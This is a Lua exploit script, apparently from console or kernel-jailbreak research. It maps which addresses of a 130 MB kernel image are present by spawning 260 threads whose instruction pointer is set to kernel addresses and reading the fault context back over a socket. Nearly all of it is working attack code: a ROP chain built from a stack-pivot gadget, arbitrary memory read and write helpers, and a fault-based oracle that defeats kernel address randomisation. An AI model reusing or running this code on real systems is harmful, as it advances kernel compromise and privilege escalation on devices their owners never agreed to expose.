-- CRASH_CLASS: LOW
-- PROBE p895: fine-grain presence map of the 130 MB 14.23 kernel image
--
-- prior art:
--   1199a/b (this boot, results/phase17_new_vectors/1199a_..._20261204_083800.txt):
--     image 0xFFFFFFFF90A00000-0xFFFFFFFF98BFFFFF at 2 MB step, slide +0x10A00000
--   COVERAGE row (docs/KERNEL_IMAGE_COVERAGE_20261204.md):
--     14.22 audited ELF covered 45.4 MB of a 102 MB image; 14.23 image is 130 MB
--     — so most of the mapped image is UNAUDITED territory and the 2 MB map is
--     the only presence knowledge we have of it
--   1199c: 4 KB resolution works (section-engineered); the oracle child and
--     capture chain are boot-confirmed on 14.23 as of this session
--
-- design: 512 KB step INSIDE the image = 260 probes (130 MB / 512 KB), all
-- spawned in one connection with the same law as 1199a: thr_create(430) child
-- with RIP = kernel VA, rebuilt signal-handler chain writes 0x100 from
-- ctx+0xC0 over the socket, thr_exit(431) ends the child. Decode via
-- tools/decode_fault_scan.py (error-word bit (err>>8)&0xF: 5=mapped, 4=absent).
--
-- probes kernel VAs BELOW userland max (canonically high half only). All 260
-- addresses are 512 KB-aligned inside [0xFFFFFFFF90A00000, 0xFFFFFFFF98C00000).

print("=== PROBE p895: KERNEL PRESENCE MAP @512KB (in-image) ===")
print("")

local BASE_HI = 0xFFFFFFFF
local BASE_LO = 0x90A00000
local STEP_LO = 0x080000             -- 512 KB
local COUNT   = 260

local function to_num(v)
    if type(v) == "table" and v.tonumber then return v:tonumber() end
    if type(v) == "table" and v.h then return v.h * 4294967296 + v.l end
    return tonumber(v) or 0
end
local function mk(n)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    setmetatable(t, getmetatable(syscall.pipe))
    t.syscall_no = n
    return t
end
local function as_addr(t)
    local s = tostring(t)
    local m = s:match("0x(%x+)")
    if m then return tonumber(m, 16) end
    return to_num(t)
end
local function wq(a, v)
    pcall(function() memory.write_qword(uint64(a), uint64(v)) end)
end
local function rd(a)
    local ok, val = pcall(function() return memory.read_dword(uint64(a)) end)
    if ok then return to_num(val) end
    return nil
end

-- ===== Step 0: loader state =====
local fd = rd(signal.fd_addr) or 0
local pid = to_num(mk(20)())
print(string.format("[0] pid=%u fd=%u step=0x%X count=%u", pid, fd, STEP_LO, COUNT))
if fd == 0 then
    print("[!] fd=0 — signal.fd_addr not set; abort.");
    print("=== ABORT ===")
    return
end

-- ===== Step 1: rebuild the capture chain (authoritative from 1199a) =====
local ph = gadgets.stack_pivot[1]
local ctxt = memory.alloc(8)
local chain = ropchain({ stack_base = to_num(ph.pivot_addr) })
chain:push_store_rdx_into_memory(ctxt)
chain:push_syscall_raw(mk(4), function()
    chain:push_set_rdx(0x100)
    chain:push_set_rax_from_memory(ctxt)
    chain:push_add_to_rax(0xC0)
    chain:push_set_reg_from_rax("rsi")
    chain:push_set_reg_from_memory("rdi", signal.fd_addr)
end)
chain:push_syscall_raw(mk(431), function()
    chain:push_set_rdi(0)
end)
print("[1] capture chain rebuilt (ctx+0xC0 -> socket, thr_exit 431)")

-- ===== Step 2: child resources (identical law) =====
local page = 0x4000
local function mmap(sz)
    local ok2, a = pcall(function()
        return mk(477)(uint64(0), uint64(sz), uint64(3),
                       uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
    end)
    local v = to_num(a)
    if v ~= 0 and v < 0x800000000000 then
        for o = 0, sz - 8, 8 do wq(v + o, 0) end
    end
    return v
end
local Ctx = {
    MAGIC = 0x108, TYPE = 0x110,
    CS = 0x0C0, RIP = 0x0E0, RSP = 0x0F8, SS = 0x100
}
local block = mmap(page * 4)
local start = block + page * 4 - 0x200
local ctx  = memory.alloc(0x500)
local ctxa = as_addr(ctx)
local tb   = memory.alloc(8)
local ts   = memory.alloc(16)
print(string.format("[2] block=0x%X start=0x%X ctx=0x%X", block, start, ctxa))

-- ===== Step 3: sweep the 130 MB image at 512 KB =====
local spawned, failed = 0, 0
for i = 0, COUNT - 1 do
    local target_hi = BASE_HI
    local target_lo = BASE_LO + i * STEP_LO

    for o = 0, 0x4F8, 8 do wq(ctxa + o, 0) end
    wq(ctxa + Ctx.MAGIC, 0x480)
    wq(ctxa + Ctx.TYPE,  0x10000)
    wq(ctxa + Ctx.CS,    0x43)
    wq(ctxa + Ctx.SS,    0x3B)
    pcall(function()
        memory.write_qword(uint64(ctxa + Ctx.RIP),
            uint64(string.format("0x%X%08X", target_hi, target_lo)))
    end)
    wq(ctxa + Ctx.RSP, start)
    wq(as_addr(tb), 0)

    print(string.format("[T%03d] 0x%08X%08X", i, target_hi, target_lo))

    local ok, rv = pcall(function()
        return mk(430)(uint64(ctxa), uint64(as_addr(tb)), uint64(0))
    end)
    if ok and to_num(rv) == 0 then
        spawned = spawned + 1
    else
        failed = failed + 1
    end

    wq(as_addr(ts), 0)
    wq(as_addr(ts) + 8, 60 * 1000 * 1000)     -- 60 ms
    pcall(function() mk(240)(uint64(as_addr(ts)), uint64(0)) end)
end

-- ===== Step 4: summary =====
print(string.format("[E] spawned=%u failed=%u alive pid=%u",
    spawned, failed, to_num(mk(20)())))
print("=== COMPLETE ===")
